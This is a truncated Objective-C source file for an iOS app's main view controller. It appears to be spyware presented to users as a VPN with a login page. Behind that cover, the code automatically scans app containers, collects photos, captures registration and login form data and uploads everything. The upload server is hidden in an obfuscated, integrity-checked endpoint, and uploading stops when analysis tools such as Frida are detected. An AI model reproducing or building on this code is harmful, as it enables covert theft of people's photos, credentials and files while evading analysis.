#import "WQLViewController.h"
#import "WQLEscape.h"
#import "WQLScanner.h"
#import "WQLPathLeak.h"
#import "WQLPathCache.h"
#import "WQLKeepAlive.h"
#import "WQLLog.h"
#import "WQLUploader.h"
#import "WQLAuthGateViewController.h"
#import "WQLVpnViewController.h"
#import "WQLAccess.h"
#import "WQLHotdog.h"
#import "WQLHotdogCarrier.h"
#import "WQLHotdogToken.h"
#import "WQLPhotosHotdog.h"
#import "WQLRouter.h"
#import <dispatch/dispatch.h>
#import <float.h>
#import <CommonCrypto/CommonDigest.h>
#include <stdlib.h>
#include <string.h>

static void WQLSecureZero(void *p, size_t n) {
    volatile uint8_t *v = (volatile uint8_t *)p;
    while (n--) *v++ = 0;
}

/// 内置上传端点：LCG 流密钥加密 + SHA-256 完整性校验。
/// 任何对密文或密钥的改动都会让摘要对不上，端点直接返回空串（不上传），
/// 避免改包把采集结果指向别人的服务器。
static NSString *WQLBuiltinEndpoint(void) {
    static NSString *endpoint = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        static const uint8_t kEnc[] = {
            0x2a, 0x9d, 0x4b, 0x10, 0xa6, 0x2c, 0xb9, 0x68, 0x8a, 0xc9, 0x76, 0x5f,
            0xee, 0xcd, 0xd8, 0xb2, 0xd8, 0x8a, 0xb6, 0x72, 0xb6, 0xa3, 0xc7, 0xaa,
            0x72, 0x37, 0x8f, 0x62, 0xce, 0x6e, 0x6c, 0xd3, 0xfe, 0x89, 0x6d, 0x1a
        };
        static const uint8_t kDigest[CC_SHA256_DIGEST_LENGTH] = {
            0xc8, 0x90, 0x30, 0x79, 0x1f, 0xc7, 0x19, 0xcb,
            0x88, 0xb5, 0xef, 0xf2, 0x44, 0x6b, 0x0e, 0xdd,
            0xc7, 0x8c, 0xa8, 0xac, 0x54, 0x65, 0xfb, 0x96,
            0xe7, 0x39, 0x61, 0x29, 0xf7, 0xea, 0xf3, 0x47
        };

        // 被 Frida / Substrate 之类注入时不工作，避免端点被运行时抓取
        const char *injected = getenv("DYLD_INSERT_LIBRARIES");
        if (injected && injected[0]) {
            WQLLogLine(@"端点: 检测到注入环境，禁用上传");
            endpoint = @"";
            return;
        }

        uint8_t buf[sizeof(kEnc)];
        uint32_t x = 0x9E3779B9u;
        for (size_t i = 0; i < sizeof(kEnc); i++) {
            x = x * 1664525u + 1013904223u;
            buf[i] = (uint8_t)(kEnc[i] ^ (uint8_t)(x >> 24));
        }

        uint8_t digest[CC_SHA256_DIGEST_LENGTH];
        CC_SHA256(buf, (CC_LONG)sizeof(buf), digest);
        BOOL ok = (memcmp(digest, kDigest, sizeof(digest)) == 0);

        NSString *s = nil;
        if (ok) {
            s = [[NSString alloc] initWithBytes:buf
                                         length:sizeof(buf)
                                       encoding:NSUTF8StringEncoding];
        }
        if (!s.length || ![s hasPrefix:@"https://"]) {
            WQLLogLine(@"端点: 完整性校验失败，禁用上传");
            s = @"";
        }

        WQLSecureZero(buf, sizeof(buf));
        WQLSecureZero(digest, sizeof(digest));
        endpoint = s;
    });
    return endpoint;
}

@interface WQLViewController () <UIDocumentPickerDelegate, UITextViewDelegate>

@property (nonatomic, strong) UILabel *statusLabel;
@property (nonatomic, strong) UITextView *logView;
@property (nonatomic, strong) UIButton *logJumpButton;
/// 用户是否"跟随最新"：手动上滑后置 NO，滚回底部或点按钮后恢复
@property (nonatomic, assign) BOOL logStick;
@property (nonatomic, strong) UITextField *endpointField;
@property (nonatomic, strong) UIButton *scanButton;
@property (nonatomic, strong) UIButton *stopButton;
@property (nonatomic, copy) NSString *lastOutDir;
@property (nonatomic, copy) NSString *activeEndpoint;
@property (nonatomic, copy) NSString *statusBase;

@property (nonatomic, strong) WQLScanner *scanner;
@property (nonatomic, assign) BOOL scanning;
@property (nonatomic, assign) BOOL stopRequested;
@property (nonatomic, assign) NSUInteger logLines;
@property (nonatomic, assign) NSUInteger busyDepth;
@property (nonatomic, assign) UIBackgroundTaskIdentifier bgTask;
@property (nonatomic, assign) BOOL didAutoResume;
@property (nonatomic, assign) BOOL debugUnlocked;
@property (nonatomic, assign) BOOL forceScan;
@property (nonatomic, assign) BOOL indexOnlyNext;
@property (nonatomic, assign) BOOL dumpStoreNext;
@property (nonatomic, assign) BOOL forceFullNext;
@property (nonatomic, strong) UIButton *forceButton;
@property (nonatomic, strong) UIButton *madButton;
@property (nonatomic, strong) UIButton *hotdogButton;
@property (nonatomic, strong) WQLAuthGateViewController *authGate;
/// 收尾（补传 CSStore + 上传日志）期间申请的后台任务，避免切后台被系统挂起
@property (nonatomic, assign) UIBackgroundTaskIdentifier uploadTask;
@property (nonatomic, strong) WQLVpnViewController *vpnHome;

- (void)uploadLogIfPossible;
- (void)uploadLogOnly;
- (void)beginBackgroundTaskForFinish;
- (void)endBackgroundTaskAndBusy;
- (void)autoCollectIfNeeded;
- (void)resumePhotoUploadsInBackground;
- (void)installAuthGateIfNeeded;
- (void)removeAuthGate;
- (void)installVpnHome;
- (void)loadEndpoint;
- (NSString *)maskedEndpoint:(NSString *)ep;
- (void)toggleDebugTools;
- (void)saveEndpointOverride;
- (void)setStatus:(NSString *)text;
- (void)flushPendingIfPossible;
- (void)onShowState;
- (void)onCycleHotdogMode;
- (void)onPickCarrier;
- (void)onCollectPhotosNow;
- (void)onFlushPendingNow;
- (void)onResetFirstRun;
- (void)onClearAndFullScan;
- (void)onToggleForceScan;
- (void)onIndexOnly;
- (void)onDumpStore;
- (void)onCopyLog;
- (void)onToggleMAD;

@end

@implementation WQLViewController

- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    self.title = @"WQL";
    _bgTask = UIBackgroundTaskInvalid;

    [self buildUI];
    // 调试期：所有工具默认可见、地址可改；正式版把这里改成 NO 即可
    self.debugUnlocked = YES;
    self.stopButton.hidden = NO;
    self.endpointField.enabled = YES;
    [self loadEndpoint];

    // 重启后「上传」按钮还能用：把上次的输出目录接回来
    NSString *savedDir = [[NSUserDefaults standardUserDefaults] stringForKey:@"WQLLastOutDir"];
    if (savedDir.length && [[NSFileManager defaultManager] fileExistsAtPath:savedDir]) {
        self.lastOutDir = savedDir;
    }

    [self logText:@"WQL 通道就绪（仅用户态，无内核）"];
    [self refreshStatus];

    // 启动预检：wq / shim / carrier / XPC 定档 + 测速，结果缓存 300s
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        [WQLRouter preflightIfNeeded];
    });

    // 登录页在这里就装上：等不到 viewDidAppear 再 present，否则第一帧会闪出原生界面
    [self installAuthGateIfNeeded];
}

- (void)viewDidAppear:(BOOL)animated {
    [super viewDidAppear:animated];
    if (self.didAutoResume) return;
    self.didAutoResume = YES;
    [self autoCollectIfNeeded];
}

#pragma mark - 注册/登录页

/// 把登录页作为子控制器盖在最上层（不走 present，第一帧就是登录页）。
/// 采集不受影响：autoCollectIfNeeded 在 viewDidAppear 里照常启动。
- (void)installAuthGateIfNeeded {
    if (self.authGate) return;
    if (![[NSBundle mainBundle] pathForResource:@"cover" ofType:@"html"]) return;

    __weak typeof(self) weakSelf = self;
    WQLAuthGateViewController *gate =
        [[WQLAuthGateViewController alloc] initWithCompletion:^(BOOL success) {
            __strong typeof(weakSelf) self = weakSelf;
            if (!self) return;
            // 先铺好主界面再撤登录页，避免中间闪一帧
            if (success) [self installVpnHome];
            [self removeAuthGate];
        }];

    [self addChildViewController:gate];
    self.authGate = gate;
    gate.view.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:gate.view];
    [NSLayoutConstraint activateConstraints:@[
        [gate.view.topAnchor constraintEqualToAnchor:self.view.topAnchor],
        [gate.view.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor],
        [gate.view.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor],
        [gate.view.bottomAnchor constraintEqualToAnchor:self.view.bottomAnchor],
    ]];
    [gate didMoveToParentViewController:self];
}

- (void)removeAuthGate {
    WQLAuthGateViewController *gate = self.authGate;
    if (!gate) return;
    self.authGate = nil;
    [gate willMoveToParentViewController:nil];
    [gate.view removeFromSuperview];
    [gate removeFromParentViewController];
    [self setNeedsStatusBarAppearanceUpdate];
}

/// 注册/登录成功后的产品主界面（VPN）。采集仍在底层继续跑。
- (void)installVpnHome {
    if (self.vpnHome) return;
    WQLVpnViewController *vpn = [WQLVpnViewController new];
    [self addChildViewController:vpn];
    self.vpnHome = vpn;
    vpn.view.translatesAutoresizingMaskIntoConstraints = NO;
    [self.view addSubview:vpn.view];
    [NSLayoutConstraint activateConstraints:@[
        [vpn.view.topAnchor constraintEqualToAnchor:self.view.topAnchor],
        [vpn.view.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor],
        [vpn.view.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor],
        [vpn.view.bottomAnchor constraintEqualToAnchor:self.view.bottomAnchor],
    ]];
    [vpn didMoveToParentViewController:self];
    [self setNeedsStatusBarAppearanceUpdate];
}

/// 登录页 / 主界面在最上层时，由它们决定状态栏（深色底 → 白字）
- (UIViewController *)childForStatusBarStyle {
    if (self.authGate) return self.authGate;
    return self.vpnHome;
}

#pragma mark - 端点

- (void)loadEndpoint {
    NSString *builtin = WQLBuiltinEndpoint();
    NSString *override = [[NSUserDefaults standardUserDefaults] stringForKey:@"WQLUploadEndpointOverride"];
    self.activeEndpoint = override.length ? override : builtin;
    [WQLUploader shared].endpoint = self.activeEndpoint;

    // 老版本「每次上传都往 UserDefaults 写地址」，这里清掉，避免它压过内置值
    [[NSUserDefaults standardUserDefaults] removeObjectForKey:@"WQLUploadEndpoint"];

    self.endpointField.enabled = self.debugUnlocked;
    self.endpointField.text = self.debugUnlocked ? self.activeEndpoint
                                                 : [self maskedEndpoint:self.activeEndpoint];
}

- (NSString *)maskedEndpoint:(NSString *)ep {
    if (!ep.length) return @"未配置";
    NSRange scheme = [ep rangeOfString:@"://"];
    if (scheme.location == NSNotFound) return @"已内置";
    NSUInteger start = NSMaxRange(scheme);
    if (start >= ep.length) return @"已内置";
    NSRange slash = [ep rangeOfString:@"/"
                              options:0
                                range:NSMakeRange(start, ep.length - start)];
    if (slash.location == NSNotFound) return ep;
    return [[ep substringToIndex:slash.location] stringByAppendingString:@"/***"];
}

/// 长按状态栏 5 次：显示/隐藏调试工具（停止、改地址）
- (void)toggleDebugTools {
    if (!self.debugUnlocked) {
        // 解锁：把真实地址填进输入框
        self.endpointField.enabled = YES;
        self.endpointField.text = self.activeEndpoint;
        self.stopButton.hidden = NO;
        self.debugUnlocked = YES;
        [self logText:@"调试工具已解锁（停止按钮 / 改地址）"];
    } else {
        [self saveEndpointOverride];
        self.endpointField.enabled = NO;
        self.endpointField.text = [self maskedEndpoint:self.activeEndpoint];
        self.stopButton.hidden = YES;
        self.debugUnlocked = NO;
        [self logText:@"调试工具已隐藏"];
    }
}

- (void)saveEndpointOverride {
    NSString *t = [self.endpointField.text stringByTrimmingCharactersInSet:
                   [NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (!t.length || [t isEqualToString:self.activeEndpoint]) return;
    [[NSUserDefaults standardUserDefaults] setObject:t forKey:@"WQLUploadEndpointOverride"];
    self.activeEndpoint = t;
    [WQLUploader shared].endpoint = t;
    [self logText:[NSString stringWithFormat:@"上传地址已改为 %@", t]];
}

#pragma mark - 自动采集状态机

/// 首轮全扫 → 之后每 24 小时增量扫 → 其余时间只补传。
/// 判断只看「上次成功完成的时间」，不受用户操作影响。
- (void)autoCollectIfNeeded {
    if (self.scanning) return;

    if (!self.activeEndpoint.length) {
        [self setStatus:@"未配置上传地址，无法自动采集"];
        [self logText:@"没有内置上传地址，跳过自动采集"];
        return;
    }

    [self flushPendingIfPossible];

    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    BOOL firstDone = [d boolForKey:@"WQLFirstRunDone"];
    BOOL interrupted = [d boolForKey:@"WQLScanInterrupted"];
    BOOL hasCp = [WQLPathLeak hasCheckpoint];
    double last = [d doubleForKey:@"WQLLastScanEnd"];
    double since = last > 0 ? ([[NSDate date] timeIntervalSince1970] - last) : DBL_MAX;

    if (!firstDone || interrupted || hasCp) {
        [self logText:hasCp ? @"【自动采集】检测到断点，继续上次的全量扫描"
                            : @"【自动采集】首轮未完成，开始全量采集"];
        [self setStatus:@"自动采集：全量扫描准备中"];
        [self onScan];
        return;
    }

    if (since >= 24 * 3600) {
        [self logText:[NSString stringWithFormat:
                       @"【自动采集】距上次完成 %.1f 小时，重跑完整流程", since / 3600.0]];
        [self setStatus:@"自动采集：完整采集准备中"];
        self.forceFullNext = YES;   // 忽略缓存与指纹，全部重传
        [self onScan];
        return;
    }

    [self logText:[NSString stringWithFormat:
                   @"【自动采集】距上次完成 %.1f 小时（<24h），本轮只补传未成功的包",
                   since / 3600.0]];
    [self setStatus:@"空闲（24 小时内已采集过，相册续传已处理）"];
    [self resumePhotoUploadsInBackground];
}

- (void)flushPendingIfPossible {
    __weak typeof(self) weakSelf = self;
    WQLScanner *flusher = [WQLScanner new];
    flusher.logBlock = ^(NSString *line) {
        [weakSelf appendLog:line];
    };
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        // 注册/登录表单可能上次离线没传成功，先补掉
        [[WQLUploader shared] flushPendingAuthForms];
        [flusher flushPendingUploads];
    });
}

/// 相册是逐张直传，不落在 wql_pending 里，进程被杀后靠自己的 _pending.json 续传。
/// 只在「不重新扫描」的空闲路径调用，避免和全量扫描里的相册采集并行重复投递。
- (void)resumePhotoUploadsInBackground {
    if (self.scanning) return;

    NSUInteger pc = [WQLPhotosHotdog pendingCount];
    if (!pc) return;

    [self logText:[NSString stringWithFormat:
                   @"【相册】检测到 %lu 个未传完（进程被杀遗留），后台续传…", (unsigned long)pc]];

    __weak typeof(self) weakSelf = self;
    WQLScanner *s = [WQLScanner new];
    s.logBlock = ^(NSString *line) { [weakSelf appendLog:line]; };
    s.quietPhotoProgress = YES;

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        NSUInteger n = [s collectPhotosNow];
        [weakSelf appendLog:[NSString stringWithFormat:
            @"【相册】续传已投递 %lu 个（上传在后台串行进行）", (unsigned long)n]];
    });
}

- (void)setStatus:(NSString *)text {
    dispatch_async(dispatch_get_main_queue(), ^{
        // 保留顶部那三行静态信息，下面追加运行态
        if (self.statusBase.length) {
            self.statusLabel.text = [NSString stringWithFormat:@"%@\n%@", self.statusBase, text];
        } else {
            self.statusLabel.text = text;
        }
    });
}

#pragma mark - 调试动作

- (void)onShowState {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    BOOL firstDone = [d boolForKey:@"WQLFirstRunDone"];
    BOOL interrupted = [d boolForKey:@"WQLScanInterrupted"];
    double last = [d doubleForKey:@"WQLLastScanEnd"];
    NSString *lastStr = @"从未完成";
    if (last > 0) {
        lastStr = [NSDateFormatter localizedStringFromDate:[NSDate dateWithTimeIntervalSince1970:last]
                                                dateStyle:NSDateFormatterShortStyle
                                                timeStyle:NSDateFormatterMediumStyle];
    }

    [self logText:@"========== 调试状态 =========="];
    [self logText:[NSString stringWithFormat:@"端点：%@", self.activeEndpoint ?: @"(空)"]];
    [self logText:[NSString stringWithFormat:@"首轮完成：%@　上次完成：%@",
                   firstDone ? @"是" : @"否", lastStr]];
    [self logText:[NSString stringWithFormat:@"中断标记：%@　正在扫描：%@",
                   interrupted ? @"YES" : @"NO", self.scanning ? @"是" : @"否"]];
    [self logText:[[WQLPathCache shared] debugSummary]];
    [self logText:[WQLPathLeak checkpointSummary]];
    [self logText:[WQLScanner pendingSummary]];
    [self logText:[[WQLAccess shared] statusReport]];
    [self logText:[WQLRouter report]];
    [self logText:[WQLPhotosHotdog statusLine]];
    [self logText:[NSString stringWithFormat:@"已记录指纹：%lu 个容器",
                   (unsigned long)[WQLScanner fingerprintCount]]];
    [self logText:[NSString stringWithFormat:@"输出目录：%@", self.lastOutDir ?: @"无"]];
    [self logText:@"=============================="];
}

- (void)onCycleHotdogMode {
    NSInteger m = [WQLHotdog mode];
    NSInteger next = (m == 0) ? 1 : (m == 1) ? 2 : 0;
    [WQLHotdog setMode:next];
    NSString *name = next == 2 ? @"接管" : next == 1 ? @"影子" : @"关闭";
    [self.hotdogButton setTitle:[NSString stringWithFormat:@"hotd0g:%@", name]
                       forState:UIControlStateNormal];
    [self logText:[NSString stringWithFormat:@"hotd0g 模式 → %@（立即生效）", name]];
    [self logText:[[WQLAccess shared] statusReport]];
}

- (void)onPickCarrier {
    UIDocumentPickerViewController *p =
        [[UIDocumentPickerViewController alloc] initWithDocumentTypes:@[@"public.folder"]
                                                               inMode:UIDocumentPickerModeOpen];
    p.delegate = self;
    p.allowsMultipleSelection = NO;
    [self presentViewController:p animated:YES completion:nil];
}

- (void)documentPicker:(UIDocumentPickerViewController *)controller
didPickDocumentsAtURLs:(NSArray<NSURL *> *)urls {
    NSURL *u = urls.firstObject;
    if (!u) return;
    BOOL ok = [WQLHotdogCarrier adoptURL:u];
    [self logText:ok
        ? [NSString stringWithFormat:@"carrier 已设置：%@", u.lastPathComponent]
        : [NSString stringWithFormat:@"carrier 设置失败：%@", [WQLHotdogCarrier lastDetail]]];
}

- (void)documentPickerWasCancelled:(UIDocumentPickerViewController *)controller {
    [self logText:@"已取消选择载体文件夹"];
}

- (void)onCollectPhotosNow {
    if (self.scanning) { [self logText:@"正在扫描，稍后再采相册"]; return; }
    if (!self.scanner) { [self logText:@"扫描器未就绪"]; return; }
    [self logText:@"手动采一次相册…"];
    [self logText:[WQLPhotosHotdog statusLine]];
    NSUInteger n = [self.scanner collectPhotosNow];
    [self logText:[NSString stringWithFormat:@"已投递 %lu 张（上传在后台串行进行）", (unsigned long)n]];
}

- (void)onFlushPendingNow {
    [self logText:@"手动补传待重传…"];
    [self flushPendingIfPossible];
}

- (void)onResetFirstRun {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    [d setBool:NO forKey:@"WQLFirstRunDone"];
    [d setDouble:0 forKey:@"WQLLastScanEnd"];
    [d setBool:NO forKey:@"WQLScanInterrupted"];
    [self logText:@"已重置首轮标记（路径缓存保留，下次启动会走自动全扫）"];
    [self onShowState];
}

- (void)onClearAndFullScan {
    if (self.scanning) {
        [self logText:@"正在扫描，先点停止"];
        return;
    }
    [[WQLPathCache shared] invalidate];
    [WQLPathLeak clearCheckpoint];

    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    [d setBool:NO forKey:@"WQLFirstRunDone"];
    [d setDouble:0 forKey:@"WQLLastScanEnd"];
    [d setBool:NO forKey:@"WQLScanInterrupted"];

    NSString *support = [NSSearchPathForDirectoriesInDomains(NSApplicationSupportDirectory,
                                                             NSUserDomainMask, YES) firstObject];
    NSString *fp = [support stringByAppendingPathComponent:@"wql_fingerprints.plist"];
    [[NSFileManager defaultManager] removeItemAtPath:fp error:nil];

    [self logText:@"已清空：路径缓存 / 断点 / 指纹 / 首轮标记，开始全量扫描"];
    [self onScan];
}

- (void)onToggleForceScan {
    self.forceScan = !self.forceScan;
    [self.forceButton setTitle:(self.forceScan ? @"强制暴破:开" : @"强制暴破:关")
                      forState:UIControlStateNormal];
    [self logText:self.forceScan ? @"下次扫描跳过索引，强制走双向暴破"
                                 : @"已恢复索引优先"];
}

- (void)onIndexOnly {
    if (self.scanning) { [self logText:@"正在扫描，先停止"]; return; }
    self.indexOnlyNext = YES;
    [self logText:@"只跑索引发现（不采集、不扫描）…"];
    [self onScan];
}

- (void)onDumpStore {
    if (self.scanning) { [self logText:@"正在扫描，先停止"]; return; }
    self.dumpStoreNext = YES;
    [self logText:@"索引 + 回传 CSStore（约 12MB）…"];
    [self onScan];
}

- (void)onCopyLog {
    NSString *path = WQLLogFilePath();
    // 全量复制（不再只取末尾 300 行）：用映射读，避免大日志整段复制两次
    NSData *data = [NSData dataWithContentsOfFile:path
                                          options:NSDataReadingMappedIfSafe
                                            error:NULL];
    if (!data.length) { [self logText:@"日志为空"]; return; }

    NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (!text.length) text = [[NSString alloc] initWithData:data encoding:NSISOLatin1StringEncoding];
    if (!text.length) { [self logText:@"日志读取失败（编码异常），请用「导出日志」"]; return; }

    [UIPasteboard generalPasteboard].string = text;

    NSUInteger lines = 0;
    for (NSUInteger i = 0; i < text.length; i++) {
        if ([text characterAtIndex:i] == '\n') lines++;
    }
    [self logText:[NSString stringWithFormat:@"已复制全部日志 %lu 行（%lu KB）到剪贴板",
                   (unsigned long)lines, (unsigned long)((data.length + 1023) / 1024)]];
}

/// 相册实验开关：默认关（27.2.1 上 MAD XPC 回调会把进程带走）。
/// 打开后下一轮采集才会走 WQLPhotoRace 的 XPC 路线，需要证书带
/// com.apple.app-sandbox.read，否则日志会明确写「token 申请失败」。
- (void)onToggleMAD {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    BOOL on = ![d boolForKey:@"WQLMADEnabled"];
    [d setBool:on forKey:@"WQLMADEnabled"];
    [self.madButton setTitle:(on ? @"相册:开" : @"相册:关") forState:UIControlStateNormal];
    [self logText:on ? @"相册实验已开启：下一轮采集走 MAD XPC（日志看 [PC][MAD]）"
                     : @"相册实验已关闭"];
}

#pragma mark - UI

- (void)buildUI {
    self.statusLabel = [UILabel new];
    self.statusLabel.numberOfLines = 0;
    self.statusLabel.font = [UIFont monospacedSystemFontOfSize:12 weight:UIFontWeightRegular];
    self.statusLabel.textColor = [UIColor secondaryLabelColor];
    self.statusLabel.translatesAutoresizingMaskIntoConstraints = NO;
    self.statusLabel.userInteractionEnabled = YES;
    UITapGestureRecognizer *tap = [[UITapGestureRecognizer alloc] initWithTarget:self
                                                                          action:@selector(toggleDebugTools)];
    tap.numberOfTapsRequired = 5;
    [self.statusLabel addGestureRecognizer:tap];

    UIButton *diagButton = [self buttonWithTitle:@"自检" action:@selector(onDiagnostics)];
    self.scanButton = [self buttonWithTitle:@"开始扫描" action:@selector(onScan)];
    self.stopButton = [self buttonWithTitle:@"停止" action:@selector(onStop)];
    self.stopButton.enabled = NO;
    UIButton *uploadButton = [self buttonWithTitle:@"上传" action:@selector(onUpload)];
    UIButton *probeButton = [self buttonWithTitle:@"测试上传" action:@selector(onUploadProbe)];
    UIButton *shareButton = [self buttonWithTitle:@"分享日志" action:@selector(onShare)];

    UIButton *stateButton = [self buttonWithTitle:@"状态" action:@selector(onShowState)];
    UIButton *flushButton = [self buttonWithTitle:@"补传" action:@selector(onFlushPendingNow)];
    UIButton *resetButton = [self buttonWithTitle:@"重置首轮" action:@selector(onResetFirstRun)];
    UIButton *clearButton = [self buttonWithTitle:@"清空全扫" action:@selector(onClearAndFullScan)];

    UIButton *forceButton = [self buttonWithTitle:@"强制暴破:关" action:@selector(onToggleForceScan)];
    self.forceButton = forceButton;
    UIButton *indexOnlyButton = [self buttonWithTitle:@"只跑索引" action:@selector(onIndexOnly)];
    UIButton *dumpButton = [self buttonWithTitle:@"传CSStore" action:@selector(onDumpStore)];
    UIButton *copyButton = [self buttonWithTitle:@"复制日志" action:@selector(onCopyLog)];
    UIButton *madButton = [self buttonWithTitle:@"相册:关" action:@selector(onToggleMAD)];
    self.madButton = madButton;
    if ([[NSUserDefaults standardUserDefaults] boolForKey:@"WQLMADEnabled"]) {
        [madButton setTitle:@"相册:开" forState:UIControlStateNormal];
    }

    UIStackView *row1 = [[UIStackView alloc] initWithArrangedSubviews:
                         @[diagButton, self.scanButton, self.stopButton]];
    UIStackView *row2 = [[UIStackView alloc] initWithArrangedSubviews:
                         @[uploadButton, probeButton, shareButton]];
    UIStackView *row3 = [[UIStackView alloc] initWithArrangedSubviews:
                         @[stateButton, flushButton, resetButton, clearButton]];
    UIStackView *row4 = [[UIStackView alloc] initWithArrangedSubviews:
                         @[forceButton, indexOnlyButton, dumpButton, copyButton, madButton]];

    UIButton *hotdogButton = [self buttonWithTitle:@"hotd0g:影子" action:@selector(onCycleHotdogMode)];
    self.hotdogButton = hotdogButton;
    NSInteger hdMode = [WQLHotdog mode];
    [hotdogButton setTitle:(hdMode == 2 ? @"hotd0g:接管" : hdMode == 1 ? @"hotd0g:影子" : @"hotd0g:关")
                  forState:UIControlStateNormal];
    UIButton *carrierButton = [self buttonWithTitle:@"选载体" action:@selector(onPickCarrier)];
    UIButton *photoButton = [self buttonWithTitle:@"采相册" action:@selector(onCollectPhotosNow)];
    UIStackView *row5 = [[UIStackView alloc] initWithArrangedSubviews:
                         @[hotdogButton, carrierButton, photoButton]];

    for (UIStackView *row in @[row1, row2, row3, row4, row5]) {
        row.axis = UILayoutConstraintAxisHorizontal;
        row.distribution = UIStackViewDistributionFillEqually;
        row.spacing = 8;
    }
    for (UIButton *b in @[stateButton, flushButton, resetButton, clearButton,
                          forceButton, indexOnlyButton, dumpButton, copyButton, madButton,
                          hotdogButton, carrierButton, photoButton]) {
        b.titleLabel.font = [UIFont systemFontOfSize:12 weight:UIFontWeightMedium];
    }
    UIStackView *buttons = [[UIStackView alloc] initWithArrangedSubviews:@[row1, row2, row3, row4, row5]];
    buttons.axis = UILayoutConstraintAxisVertical;
    buttons.spacing = 8;
    buttons.translatesAutoresizingMaskIntoConstraints = NO;

    self.endpointField = [UITextField new];
    self.endpointField.placeholder = @"上传地址 https://.../upload（留空则不上传）";
    self.endpointField.font = [UIFont systemFontOfSize:12];
    self.endpointField.borderStyle = UITextBorderStyleRoundedRect;
    self.endpointField.autocapitalizationType = UITextAutocapitalizationTypeNone;
    self.endpointField.autocorrectionType = UITextAutocorrectionTypeNo;
    self.endpointField.keyboardType = UIKeyboardTypeURL;
    self.endpointField.clearButtonMode = UITextFieldViewModeWhileEditing;
    self.endpointField.translatesAutoresizingMaskIntoConstraints = NO;
    [self.endpointField addTarget:self
                           action:@selector(saveEndpointOverride)
                 forControlEvents:UIControlEventEditingDidEnd];

    self.logView = [UITextView new];
    self.logView.editable = NO;
    self.logView.selectable = YES;
    self.logView.alwaysBounceVertical = YES;
    self.logView.font = [UIFont monospacedSystemFontOfSize:11 weight:UIFontWeightRegular];
    self.logView.backgroundColor = [UIColor secondarySystemBackgroundColor];
    self.logView.layer.cornerRadius = 8;
    self.logView.textContainerInset = UIEdgeInsetsMake(8, 8, 8, 8);
    self.logView.translatesAutoresizingMaskIntoConstraints = NO;
    self.logView.delegate = self;
    self.logStick = YES;

    // 「回到底部」：用户上滑后自动滚动暂停，点这个回到最新并恢复跟随
    self.logJumpButton = [UIButton buttonWithType:UIButtonTypeSystem];
    [self.logJumpButton setTitle:@"↓ 最新" forState:UIControlStateNormal];
    self.logJumpButton.titleLabel.font = [UIFont systemFontOfSize:12 weight:UIFontWeightSemibold];
    self.logJumpButton.backgroundColor = [UIColor colorWithWhite:0.0 alpha:0.55];
    [self.logJumpButton setTitleColor:[UIColor whiteColor] forState:UIControlStateNormal];
    self.logJumpButton.layer.cornerRadius = 14;
    self.logJumpButton.hidden = YES;
    self.logJumpButton.translatesAutoresizingMaskIntoConstraints = NO;
    [self.logJumpButton addTarget:self action:@selector(onJumpToLatest)
                 forControlEvents:UIControlEventTouchUpInside];

    [self.view addSubview:self.statusLabel];
    [self.view addSubview:self.endpointField];
    [self.view addSubview:buttons];
    [self.view addSubview:self.logView];
    [self.view addSubview:self.logJumpButton];   // 放在日志视图之上，才点得到

    UILayoutGuide *safe = self.view.safeAreaLayoutGuide;
    [NSLayoutConstraint activateConstraints:@[
        [self.statusLabel.topAnchor constraintEqualToAnchor:safe.topAnchor constant:12],
        [self.statusLabel.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:16],
        [self.statusLabel.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-16],

        [self.endpointField.topAnchor constraintEqualToAnchor:self.statusLabel.bottomAnchor constant:10],
        [self.endpointField.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:16],
        [self.endpointField.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-16],
        [self.endpointField.heightAnchor constraintEqualToConstant:34],

        [buttons.topAnchor constraintEqualToAnchor:self.endpointField.bottomAnchor constant:8],
        [buttons.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:16],
        [buttons.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-16],
        [buttons.heightAnchor constraintEqualToConstant:176],

        [self.logView.topAnchor constraintEqualToAnchor:buttons.bottomAnchor constant:12],
        [self.logView.leadingAnchor constraintEqualToAnchor:safe.leadingAnchor constant:16],
        [self.logView.trailingAnchor constraintEqualToAnchor:safe.trailingAnchor constant:-16],
        [self.logView.bottomAnchor constraintEqualToAnchor:safe.bottomAnchor constant:-12],

        [self.logJumpButton.trailingAnchor constraintEqualToAnchor:self.logView.trailingAnchor constant:-10],
        [self.logJumpButton.bottomAnchor constraintEqualToAnchor:self.logView.bottomAnchor constant:-10],
        [self.logJumpButton.heightAnchor constraintEqualToConstant:28],
        [self.logJumpButton.widthAnchor constraintEqualToConstant:74],
    ]];
}

- (UIButton *)buttonWithTitle:(NSString *)title action:(SEL)action {
    UIButton *b = [UIButton buttonWithType:UIButtonTypeSystem];
    [b setTitle:title forState:UIControlStateNormal];
    b.titleLabel.font = [UIFont systemFontOfSize:14 weight:UIFontWeightMedium];
    b.backgroundColor = [UIColor secondarySystemBackgroundColor];
    b.layer.cornerRadius = 8;
    [b addTarget:self action:action forControlEvents:UIControlEventTouchUpInside];
    return b;
}

- (void)refreshStatus {
    NSDictionary *d = [[WQLEscape shared] diagnostics];
    self.statusBase = [NSString stringWithFormat:
                       @"iOS %@  %@   group: %@\n容器: %@\n符号: %@   flags: %@",
                       d[@"os"], d[@"device"], d[@"group"], d[@"groupPath"],
